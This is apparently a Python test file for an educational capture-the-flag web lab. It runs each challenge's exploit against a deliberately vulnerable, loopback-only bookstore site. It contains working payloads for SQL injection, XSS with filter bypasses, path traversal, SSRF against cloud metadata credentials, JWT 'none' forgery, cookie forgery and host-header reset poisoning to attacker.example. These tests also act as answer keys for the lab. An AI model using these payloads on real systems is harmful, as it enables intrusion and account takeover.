"""Web Lab: every challenge is exploited for real against the running Bramble Books site, and must give its flag.

The oracle here is the attack itself: each test does what the third hint says (the payload a learner would send) over
real HTTP to a real server, and the flag must come back - and equal HMAC(secret, id), worked out separately. The site
runs in a thread on a free port with a test secret; the store routes are sandboxed by tests/__init__.py.
"""

from __future__ import annotations

import base64
import http.client
import json
import re
import threading
import unittest
from urllib.parse import quote, urlencode

from code_coach import weblab
from code_coach.weblab.challenges import BY_ID, CHALLENGES, SKILLS
from code_coach.weblab.flags import flag, proof_nonce
from code_coach.weblab.site import make_token, read_session, read_token, serve

SECRET = "test-secret-0123456789abcdef"
FLAG = re.compile(r"FLAG\{[0-9a-f]{16}\}")


class Lab:
    server = None
    port = 0

    @classmethod
    def up(cls):
        if cls.server is None:
            cls.server = serve(0, SECRET)
            cls.port = cls.server.server_address[1]
            threading.Thread(target=cls.server.serve_forever, daemon=True).start()
        return cls


def request(method: str, path: str, *, body: dict | None = None, cookie: str = "",
            extra: dict | None = None) -> tuple[int, dict, str]:
    lab = Lab.up()
    conn = http.client.HTTPConnection("127.0.0.1", lab.port, timeout=10)
    headers = dict(extra or {})
    data = None
    if body is not None:
        data = urlencode(body)
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    if cookie:
        headers["Cookie"] = cookie
    conn.request(method, path, body=data, headers=headers)
    r = conn.getresponse()
    text = r.read().decode("utf-8")
    out = (r.status, {k.lower(): v for k, v in r.getheaders()}, text)
    conn.close()
    return out


def get(path: str, cookie: str = ""):
    return request("GET", path, cookie=cookie)


def flags_in(text: str) -> set[str]:
    return set(FLAG.findall(text))


def expect(cid: str) -> str:
    return flag(SECRET, cid)


def login(user="guest", password="guest") -> str:
    status, headers, _ = request("POST", "/login", body={"username": user, "password": password})
    assert status == 200
    return headers["set-cookie"].split(";")[0]


class ExploitTests(unittest.TestCase):
    """One test per challenge: the attack works, and only it gives that flag."""

    @classmethod
    def setUpClass(cls):
        Lab.up()
        request("POST", "/reset")

    def test_source_comment(self):
        status, _, text = get("/")
        self.assertEqual(status, 200)
        comment = re.search(r"<!--(.*?)-->", text, re.S).group(1)
        self.assertEqual(flags_in(comment), {expect("source-comment")})

    def test_robots(self):
        _, _, robots = get("/robots.txt")
        self.assertIn("Disallow: /staff-notes/", robots)
        _, _, text = get("/staff-notes/")
        self.assertEqual(flags_in(text), {expect("robots")})

    def test_response_header(self):
        status, headers, body = get("/api/status")
        self.assertEqual(json.loads(body), {"ok": True, "open": True})
        self.assertEqual(headers["x-debug-trace"], expect("response-header"))
        self.assertNotIn("FLAG", body)
        # The home page's script really asks for it (so it is in the Network tab).
        _, _, js = get("/static/app.min.js")
        self.assertIn('t("/status")', js)

    def test_js_secret(self):
        _, headers, js = get("/static/app.min.js")
        self.assertIn("javascript", headers["content-type"])
        self.assertEqual(flags_in(js), {expect("js-secret")})

    def test_js_endpoint(self):
        _, _, js = get("/static/app.min.js")
        base = re.search(r'apiBase:"([^"]+)"', js).group(1)
        path = re.search(r'function n\(\)\{return t\("([^"?]+)', js).group(1)
        self.assertIn("staffCoupons:!1", js)  # switched off in the browser...
        _, _, body = get(base + path)          # ...but the server answers anyway
        self.assertEqual(flags_in(body), {expect("js-endpoint")})

    def test_cookie_role(self):
        cookie = login()
        status, _, _ = get("/admin", cookie)
        self.assertEqual(status, 403)
        data = json.loads(base64.b64decode(cookie.split("=", 1)[1]))
        self.assertEqual(data, {"user": "guest", "role": "customer"})
        forged = base64.b64encode(json.dumps({"user": "guest", "role": "admin"}).encode()).decode()
        status, _, text = get("/admin", f"session={forged}")
        self.assertEqual(status, 200)
        self.assertEqual(flags_in(text), {expect("cookie-role")})

    def test_idor(self):
        cookie = login()
        _, _, account = get("/account", cookie)
        self.assertIn("/account/orders?id=1042", account)
        self.assertNotIn("1001", account)
        _, _, mine = get("/account/orders?id=1042", cookie)
        self.assertEqual(flags_in(mine), set())
        _, _, theirs = get("/account/orders?id=1001", cookie)
        self.assertIn("m.okafor", theirs)
        self.assertEqual(flags_in(theirs), {expect("idor")})

    def test_client_price(self):
        _, _, honest = request("POST", "/checkout", body={"book": 1, "price": 1899, "qty": 1})
        self.assertEqual(flags_in(honest), set())
        _, _, cheap = request("POST", "/checkout", body={"book": 1, "price": 1, "qty": 1})
        self.assertIn("Charged £0.01", cheap)
        self.assertEqual(flags_in(cheap), {expect("client-price")})

    def test_open_redirect(self):
        status, headers, _ = get("/logout?next=/books")
        self.assertEqual((status, headers["location"]), (302, "/books"))
        status, _, text = get("/logout?next=" + quote("https://example.com/", safe=""))
        self.assertEqual(status, 200)
        self.assertEqual(flags_in(text), {expect("open-redirect")})

    def test_xss_reflected(self):
        payload = "<img src=x onerror=alert(1)>"
        _, _, text = get("/search?q=" + quote(payload))
        self.assertIn(payload, text)  # unescaped in the page: the browser will run it
        n = proof_nonce(SECRET)
        page = "/search?q=" + quote(payload)
        _, _, got = get(f"/__proof?n={n}&page=" + quote(page, safe=""))
        self.assertEqual(got, expect("xss-reflected"))
        # A clean search earns nothing, and the wrong token is refused.
        status, _, _ = get(f"/__proof?n={n}&page=" + quote("/search?q=moth", safe=""))
        self.assertEqual(status, 404)
        status, _, _ = get("/__proof?n=wrong&page=" + quote(page, safe=""))
        self.assertEqual(status, 403)

    def test_xss_stored(self):
        request("POST", "/reset")
        n = proof_nonce(SECRET)
        page = quote("/book/2", safe="")
        # A <script> review is stripped by the filter: no flag.
        request("POST", "/book/2/review", body={"name": "x", "body": "<script>alert(1)</script>"})
        status, _, _ = get(f"/__proof?n={n}&page={page}")
        self.assertEqual(status, 404)
        _, _, shown = get("/book/2")
        self.assertNotIn("<script>alert", shown)
        # An event attribute is not.
        status, _, _ = request("POST", "/book/2/review", body={"name": "x", "body": "<img src=x onerror=alert(1)>"})
        self.assertEqual(status, 302)
        _, _, shown = get("/book/2")
        self.assertIn("<img src=x onerror=alert(1)>", shown)
        _, _, got = get(f"/__proof?n={n}&page={page}")
        self.assertEqual(got, expect("xss-stored"))
        # The nested-tag trick gets through the one-pass filter too.
        request("POST", "/reset")
        request("POST", "/book/2/review", body={"name": "x", "body": "<scr<script>ipt>alert(1)</scr</script>ipt>"})
        _, _, shown = get("/book/2")
        self.assertIn("<script>alert(1)</script>", shown)
        request("POST", "/reset")

    def test_sqli_login(self):
        status, _, text = request("POST", "/login", body={"username": "'", "password": "x"})
        self.assertIn("Database error", text)  # the quote breaks the query, and the page shows it
        _, _, wrong = request("POST", "/login", body={"username": "admin", "password": "guess"})
        self.assertIn("Wrong username or password", wrong)
        status, headers, text = request("POST", "/login", body={"username": "admin'--", "password": "anything"})
        self.assertEqual(status, 200)
        self.assertEqual(flags_in(text), {expect("sqli-login")})
        self.assertEqual(read_session(headers["set-cookie"].split(";")[0])["role"], "admin")
        # The demo account signs in with no flag.
        _, _, normal = request("POST", "/login", body={"username": "guest", "password": "guest"})
        self.assertEqual(flags_in(normal), set())

    def test_sqli_union(self):
        _, _, normal = get("/books?category=fiction")
        self.assertIn("The Lighthouse Ledger", normal)
        self.assertEqual(flags_in(normal), set())
        status, _, broken = get("/books?category=" + quote("x'"))
        self.assertEqual(status, 500)
        self.assertIn("Database error", broken)
        _, _, tables = get("/books?category=" + quote("x' UNION SELECT name, sql FROM sqlite_master--"))
        self.assertIn("staff_secrets", tables)
        _, _, text = get("/books?category=" + quote("x' UNION SELECT label, value FROM staff_secrets--"))
        self.assertEqual(flags_in(text), {expect("sqli-union")})

    def test_path_traversal(self):
        _, _, catalog = get("/download?file=catalog.txt")
        self.assertIn("The Quiet Compiler", catalog)
        status, _, plain = get("/download?file=" + quote("../config/secrets.txt"))
        self.assertEqual(status, 404)  # the filter strips ../ ...
        self.assertIn("/srv/bramble/files/config/secrets.txt", plain)
        _, _, text = get("/download?file=" + quote("....//config/secrets.txt"))  # ...once
        self.assertEqual(flags_in(text), {expect("path-traversal")})

    # ── the second set ──
    def test_verbose_error(self):
        status, headers, body = get("/api/books/3")
        self.assertEqual(status, 200)
        self.assertEqual(json.loads(body)["title"], "A Field Guide to Moths")
        self.assertEqual(flags_in(body), set())
        self.assertEqual(get("/api/books/99")[0], 404)
        status, _, crash = get("/api/books/abc")
        self.assertEqual(status, 500)
        self.assertIn("Traceback", crash)
        self.assertEqual(flags_in(crash), {expect("verbose-error")})

    def test_mass_assignment(self):
        request("POST", "/reset")
        cookie = login()
        _, _, before = get("/api/profile", cookie)
        self.assertEqual(json.loads(before)["role"], "customer")
        _, _, form = get("/account/profile", cookie)
        self.assertNotIn('name="role"', form)  # the form never offers it
        _, _, honest = request("POST", "/account/profile", body={"display_name": "G", "email": "g@example.com"},
                               cookie=cookie)
        self.assertEqual(flags_in(honest), set())
        _, _, text = request("POST", "/account/profile", body={"display_name": "G", "role": "admin"}, cookie=cookie)
        self.assertEqual(flags_in(text), {expect("mass-assignment")})
        self.assertEqual(json.loads(get("/api/profile", cookie)[2])["role"], "admin")
        request("POST", "/reset")

    def test_pin_brute(self):
        request("POST", "/reset")
        found = set()
        wrong = 0
        for n in range(1000):
            _, _, text = request("POST", "/staff/door", body={"pin": f"{n:03d}"})
            if "Wrong code" in text:
                wrong += 1
                self.assertEqual(flags_in(text), set())
            else:
                found |= flags_in(text)
                break
        self.assertEqual(found, {expect("pin-brute")})

    def test_coupon_stack(self):
        _, _, once = request("POST", "/coupons", body={"book": 2, "code": "WELCOME10"})
        self.assertIn("£22.05", once)  # 2450 less 10%
        self.assertEqual(flags_in(once), set())
        _, _, twice = request("POST", "/coupons", body={"book": 2, "code": "WELCOME10,WELCOME10"})
        self.assertIn("already used", twice)
        self.assertEqual(flags_in(twice), set())
        _, _, text = request("POST", "/coupons", body={"book": 2, "code": "WELCOME10,welcome10,Welcome10"})
        self.assertIn("30% off", text)
        self.assertEqual(flags_in(text), {expect("coupon-stack")})

    def preview(self, url: str) -> dict:
        status, _, body = get("/api/preview?url=" + quote(url, safe=""))
        self.assertEqual(status, 200)
        return json.loads(body)

    def test_ssrf(self):
        self.assertEqual(self.preview("http://bramble.local/book/3")["preview"],
                         "A Field Guide to Moths by H. Okonkwo - Bramble Books")
        for blocked in ("http://localhost/", "http://127.0.0.1:8780/admin", "http://127.1/", "http://[::1]/"):
            self.assertEqual(self.preview(blocked)["status"], 403, blocked)
        self.assertEqual(self.preview("https://example.com/")["status"], 502)  # never the real internet
        listing = self.preview("http://169.254.169.254/latest/meta-data/iam/security-credentials/")["preview"]
        self.assertEqual(listing.strip(), "bramble-web")
        got = self.preview("http://169.254.169.254/latest/meta-data/iam/security-credentials/bramble-web")
        self.assertEqual(flags_in(got["preview"]), {expect("ssrf")})

    def test_jwt_none(self):
        cookie = login()
        _, _, page_ = get("/account/api", cookie)
        token = re.search(r"readonly>([^<]+)</textarea>", page_).group(1)
        self.assertEqual(token, make_token(SECRET, "guest", "customer"))
        _, _, me = request("GET", "/api/me", extra={"Authorization": "Bearer " + token})
        self.assertEqual(json.loads(me), {"user": "guest", "role": "customer"})
        # Editing the payload of a signed token is caught...
        head, _, sig = token.split(".")

        def b64(d):
            return base64.urlsafe_b64encode(json.dumps(d).encode()).decode().rstrip("=")
        forged = f"{head}.{b64({'sub': 'guest', 'role': 'admin'})}.{sig}"
        self.assertEqual(request("GET", "/api/me", extra={"Authorization": "Bearer " + forged})[0], 401)
        self.assertIsNone(read_token(SECRET, forged))
        # ...but a token that says it is not signed is not checked at all.
        unsigned = f"{b64({'alg': 'none', 'typ': 'JWT'})}.{b64({'sub': 'guest', 'role': 'admin'})}."
        status, _, me = request("GET", "/api/me", extra={"Authorization": "Bearer " + unsigned})
        self.assertEqual(status, 200)
        self.assertEqual(flags_in(me), {expect("jwt-none")})

    def test_reset_host(self):
        _, _, honest = request("POST", "/forgot", body={"username": "admin"})
        self.assertEqual(flags_in(honest), set())
        self.assertNotIn("token=", honest)  # a normal request never shows the token
        _, _, guest = request("POST", "/forgot", body={"username": "guest"}, extra={"Host": "attacker.example"})
        self.assertIn("attacker.example", guest)
        self.assertEqual(flags_in(guest), set())  # the admin is the target
        _, _, text = request("POST", "/forgot", body={"username": "admin"}, extra={"Host": "attacker.example"})
        self.assertEqual(flags_in(text), {expect("reset-host")})
        token = re.search(r"token=([\w-]+)", text).group(1)
        self.assertIn("for admin", get("/reset?token=" + token)[2])
        _, _, fwd = request("POST", "/forgot", body={"username": "admin"},
                            extra={"X-Forwarded-Host": "attacker.example"})
        self.assertEqual(flags_in(fwd), {expect("reset-host")})

    def test_every_challenge_has_an_exploit_test(self):
        tested = {name[len("test_"):].replace("_", "-") for name in dir(self) if name.startswith("test_")}
        self.assertEqual({c.id for c in CHALLENGES} - tested, set())

    def test_no_flag_leaks_from_the_ordinary_pages(self):
        request("POST", "/reset")
        for path in ("/books", "/search", "/search?q=moth", "/checkout", "/download", "/login", "/book/1",
                     "/account/orders?id=1042", "/account", "/account/profile", "/api/profile", "/account/api",
                     "/staff/door", "/staff-notes/", "/coupons", "/forgot", "/api/books/1",
                     "/api/preview?url=http://bramble.local/book/1"):
            _, _, text = get(path, login() if "account" in path or "profile" in path else "")
            if path == "/staff-notes/":
                self.assertEqual(flags_in(text), {expect("robots")})
                continue
            self.assertEqual(flags_in(text), set(), path)


class SafetyTests(unittest.TestCase):
    def test_only_loopback(self):
        for host in ("0.0.0.0", "192.168.1.5", ""):
            with self.assertRaises(ValueError):
                serve(0, SECRET, host=host)

    def test_needs_a_secret(self):
        with self.assertRaises(ValueError):
            serve(0, "")

    def test_the_download_never_reads_the_real_disk(self):
        # An absolute path to a real file is just not in the lab's dict of files.
        _, _, text = get("/download?file=" + quote("/../../../../Windows/win.ini"))
        self.assertIn("No such file", text)

    def test_flags_differ_per_secret_and_challenge(self):
        a = {flag("one-secret-xxxxxxxx", c.id) for c in CHALLENGES}
        b = {flag("two-secret-xxxxxxxx", c.id) for c in CHALLENGES}
        self.assertEqual(len(a), len(CHALLENGES))
        self.assertFalse(a & b)


class StoreTests(unittest.TestCase):
    """The tab's side: hints, flags, solved state (weblab.json is in the test sandbox)."""

    def setUp(self):
        path = weblab._path()
        if path.exists():
            path.unlink()

    def test_overview_hides_the_notes_until_solved(self):
        o = weblab.overview()
        self.assertEqual(len(o["challenges"]), len(CHALLENGES))
        self.assertEqual({s["id"] for s in o["skills"]}, set(SKILLS))
        first = o["challenges"][0]
        self.assertEqual(first["hints"], [])
        self.assertNotIn("why", first)
        self.assertNotIn("FLAG", json.dumps(o))

    def test_hints_come_one_at_a_time_and_stay(self):
        cid = "idor"
        self.assertEqual(weblab.reveal_hint(cid)["hints"], list(BY_ID[cid].hints[:1]))
        self.assertEqual(weblab.reveal_hint(cid)["hints"], list(BY_ID[cid].hints[:2]))
        for _ in range(3):
            weblab.reveal_hint(cid)
        self.assertEqual(weblab.overview()["challenges"][[c.id for c in CHALLENGES].index(cid)]["hints"],
                         list(BY_ID[cid].hints))

    def test_flags(self):
        secret = weblab.load()["secret"]
        wrong = weblab.submit_flag("idor", "FLAG{0000000000000000}")
        self.assertFalse(wrong["right"])
        self.assertEqual(wrong["note"], "Not this challenge's flag.")
        other = weblab.submit_flag("idor", flag(secret, "robots"))
        self.assertIn("Please don't look here", other["note"])
        self.assertIn("copy the whole thing", weblab.submit_flag("idor", "0000")["note"])
        right = weblab.submit_flag("idor", "  " + flag(secret, "idor").upper() + " ", today="2026-12-06")
        self.assertTrue(right["right"] and right["first"])
        self.assertEqual(right["challenge"]["solved_on"], "2026-12-06")
        self.assertIn("ownership", right["challenge"]["fix"])
        again = weblab.submit_flag("idor", flag(secret, "idor"), today="2026-12-07")
        self.assertTrue(again["right"])
        self.assertFalse(again["first"])
        self.assertEqual(again["challenge"]["solved_on"], "2026-12-06")
        self.assertEqual(weblab.overview()["solved"], 1)

    def test_routes(self):
        from fastapi import HTTPException

        from code_coach.api import server
        from code_coach.api.schemas import WebLabFlagRequest, WebLabHintRequest

        self.assertEqual(len(server.weblab_overview()["challenges"]), len(CHALLENGES))
        for call in (lambda: server.weblab_hint(WebLabHintRequest(id="nope")),
                     lambda: server.weblab_flag(WebLabFlagRequest(id="nope", flag="x"))):
            with self.assertRaises(HTTPException) as caught:
                call()
            self.assertEqual(caught.exception.status_code, 404)
        self.assertFalse(server.weblab_flag(WebLabFlagRequest(id="robots", flag="FLAG{x}"))["right"])
        self.assertEqual(server.weblab_hint(WebLabHintRequest(id="robots"))["hints"], [BY_ID["robots"].hints[0]])


class ContentTests(unittest.TestCase):
    def test_shape(self):
        ids = [c.id for c in CHALLENGES]
        self.assertEqual(len(ids), len(set(ids)))
        levels = [c.level for c in CHALLENGES]
        self.assertEqual(levels, sorted(levels))  # easiest first
        for c in CHALLENGES:
            self.assertIn(c.skill, SKILLS, c.id)
            self.assertTrue(c.start.startswith("/"), c.id)
            self.assertEqual(len(c.hints), 3, c.id)
            for text in (c.brief, c.why, c.fix, c.h1, *c.hints):
                self.assertTrue(10 < len(text) < 400, (c.id, text))


if __name__ == "__main__":
    unittest.main()
